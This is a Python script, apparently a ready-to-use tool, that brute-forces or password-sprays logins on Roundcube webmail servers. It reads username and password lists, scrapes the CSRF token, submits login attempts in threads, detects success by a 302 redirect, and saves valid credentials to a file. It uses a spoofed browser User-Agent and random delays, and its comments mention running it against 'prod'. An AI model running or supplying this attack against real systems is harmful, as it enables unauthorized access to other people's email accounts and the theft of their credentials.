import argparse
import sys
import requests
import re
import time
import random
from multiprocessing.dummy import Pool as ThreadPool

# default settingss
settings = {
    "threads": 1,        # please do not use more than 1-2 threads on real prod.
    "usernames": "users.txt",
    "passwords": "passwords.txt",
    "url": "http://localhost:8080" # example :)))
}

headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8'
}

# args parsing via cli
if len(sys.argv) > 1:
    parser = argparse.ArgumentParser(description='Roundcube Brute Tool')
    parser.add_argument('--url', '-u', type=str, help='URL')
    parser.add_argument('--threads', '-t', type=int, help='thread num please do not use more than 1 thread on prod', default=1)
    parser.add_argument('--usernames', type=str, help="your file with usernames")
    parser.add_argument('--passwords', type=str, help="your file with password")

    args = parser.parse_args()
    if args.url: settings["url"] = args.url
    if args.threads: settings["threads"] = args.threads
    if args.usernames: settings["usernames"] = args.usernames
    if args.passwords: settings["passwords"] = args.passwords

def parse_token(text):
    """trying to find csrf token in html, actually you can modify patterns"""
    patterns = [
        r'<input[^>]+name="_token"[^>]+value="([^"]+)"',
        r'value="([^"]+)"[^>]+name="_token"',
        r'request_token":"([^"]+)"'
    ]
    for p in patterns:
        token = re.findall(p, text)
        if token:
            return token[0]
    return None

def brute_worker(user_pass_tuple):
    login, password = user_pass_tuple
    login = login.strip()
    password = password.strip()
    if not login or not password: return

    url = settings['url'].rstrip('/')
    session = requests.Session()
    session.headers.update(headers)

    try:
        resp_get = session.get(url, timeout=30) #idk timeout 30 is worked for me, roundcube was very slow
        token = parse_token(resp_get.text)

        if not token:
            print(f"[-] {login}: token not found. status: {resp_get.status_code}")
            return

        payload = {
            "_token": token,
            "_task": "login",
            "_action": "login",
            "_timezone": "Europe/Moscow",
            "_url": "",
            "_user": login,
            "_pass": password
        }

        resp_post = session.post(
            f"{url}/?_task=login",
            data=payload,
            allow_redirects=False,
            timeout=30
        )

        if resp_post.status_code == 302:
            print(f"\n[+++] FOUND! {login}:{password}\n")
            with open("found.txt", "a") as f:
                f.write(f"{login}:{password}\n")
        else:
            print(f"[ ] {login}:{password} — false")

        time.sleep(random.uniform(0.5, 1.5))

    except Exception as e:
        print(f"[!] error! {login}: {str(e)}")
        time.sleep(5)

def verify():
    """initial connection to server"""
    try:
        r = requests.get(settings['url'], headers=headers, timeout=10)
        token = parse_token(r.text)
        if token:
            print(f"[*] token: {token}...")
            return True
        print("[-] connected to server, but csrf was not found in html")
        return False
    except Exception as e:
        print(f"[!!!] no connection to server: {e}")
        return False


if __name__ == "__main__":
    try:
        users = open(settings['usernames']).read().splitlines()
        pwds = open(settings['passwords']).read().splitlines()
    except FileNotFoundError as e:
        print(f"Err: file not found {e.filename}")
        sys.exit()

    print(f"Loaded: {len(users)} users, {len(pwds)} passwords.")
    print(f"THreads: {settings['threads']}")
    print("-----------------------------------------------------")

    if not verify():
        sys.exit()

    # bruting
    for current_password in pwds:
        print(f"\n[>>>] Password check: {current_password}")
        
        tasks = [(u, current_password) for u in users]
        
        pool = ThreadPool(settings['threads'])
        pool.map(brute_worker, tasks)
        pool.close()
        pool.join()
        
        time.sleep(3)

    print("\n-----------------------------------------------------")
    print("Done! results in found.txt (if found).")
